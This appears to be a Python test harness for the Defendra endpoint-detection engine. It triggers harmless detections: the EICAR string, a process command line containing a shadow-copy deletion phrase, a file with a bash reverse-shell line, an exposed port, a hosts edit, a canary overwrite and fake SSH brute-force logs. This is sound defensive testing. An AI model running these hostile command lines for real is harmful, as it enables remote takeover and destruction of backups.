"""Runs inside a subprocess with an isolated HOME. Starts the real engine, triggers threats, prints JSON.

Not collected by unittest (leading underscore). Everything is harmless: the EICAR test string, a command line
that only *contains* a ransomware-style phrase, a listening socket, and edits to files this script created.
"""
import json, os, shutil, socket, subprocess, sys, time
from pathlib import Path

home = Path(os.environ["HOME"])
work = home / "work"
for d in ("Documents", "watched", "scan", ".defendra"):
    (home / d if d != "scan" else work / d).mkdir(parents=True, exist_ok=True)
watched = home / "watched"
(watched / "hosts").write_text("127.0.0.1 localhost\n")
cfg = {"fim_watch_paths": [str(watched)], "scan_dirs": [str(work / "scan")], "canary_dirs": [str(home / "Documents")],
       "process_poll_seconds": 1, "fim_poll_seconds": 2, "network_poll_seconds": 1, "scan_new_files_seconds": 1,
       "auth_poll_seconds": 1, "desktop_notifications": False, "response_mode": "alert_only"}
(home / ".defendra" / "config.json").write_text(json.dumps(cfg))

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from defendra.engine import DefendraEngine

eng = DefendraEngine()
seen = []
eng.alerts.subscribe(seen.append)
eng.start()
time.sleep(3)                                              # let baselines and canaries settle

EICAR = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
bad_file = work / "scan" / "eicar.txt"
bad_file.write_text(EICAR)                                                                       # malware scanner
PHRASE = [sys.executable, "-c", "import time; time.sleep(30)  # vssadmin delete shadows /all"]     # portable: only the command line matters
(work / "scan" / "notes.sh").write_bytes(b"# harmless text for a pattern test\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")   # pattern rule (no antivirus reacts to this)
victim = subprocess.Popen(PHRASE)                                                                # EDR rule
srv = socket.socket(); srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind(("0.0.0.0", 4444)); srv.listen()                                                        # new exposed port
(watched / "hosts").write_text("127.0.0.1 localhost\n10.9.9.9 bank.example\n")                   # file integrity
(home / "Documents" / "~aaa_defendra_canary.docx").write_bytes(b"ENCRYPTED")                     # ransomware canary
for i in range(6):                                                                               # brute force then success
    eng.auth._handle_line(f"Dec  6 10:00:0{i} h sshd[1]: Failed password for root from 203.0.113.50 port 4000{i} ssh2")
eng.auth._handle_line("Dec  6 10:00:10 h sshd[1]: Accepted password for root from 203.0.113.50 port 40010 ssh2")
time.sleep(6)

def _readable(p):
    try:
        p.read_bytes()
        return True
    except OSError:
        return False


alive_in_alert_only = victim.poll() is None
file_in_place_in_alert_only = bad_file.exists()
# A real antivirus (for example Windows Defender) deletes or blocks the EICAR test file itself. That is the antivirus
# doing its job, but it means Defendra's own scanner never gets to see the file, so the EICAR checks cannot be judged.
av_interferes = (not bad_file.exists()) or (not _readable(bad_file))

eng.set_mode("auto")                                       # now the same detections must be contained
bad2 = work / "scan" / "eicar2.txt"
bad2.write_text(EICAR)
victim2 = subprocess.Popen(PHRASE)
time.sleep(6)
result = {
    "titles": sorted({f"{a.source}|{a.severity}|{a.title}" for a in seen}),
    "alive_in_alert_only": alive_in_alert_only,
    "file_in_place_in_alert_only": file_in_place_in_alert_only,
    "av_interferes": av_interferes,
    "auto_killed": victim2.poll() is not None,
    "auto_quarantined": (not bad2.exists()) and any((home / ".defendra" / "quarantine").glob("*eicar2*")),
    "health": {k: v["state"] for k, v in eng.health().items()},
    # Regression: auto mode once moved the system shell (the exe of the flagged `sh -c` process).
    "system_shell_intact": all(os.path.exists(os.path.realpath(p)) for p in (shutil.which("sh"), shutil.which("sleep")) if p),
}
for p in (victim, victim2):
    try: p.kill()
    except OSError: pass
eng.stop(); srv.close()
print("RESULT=" + json.dumps(result))
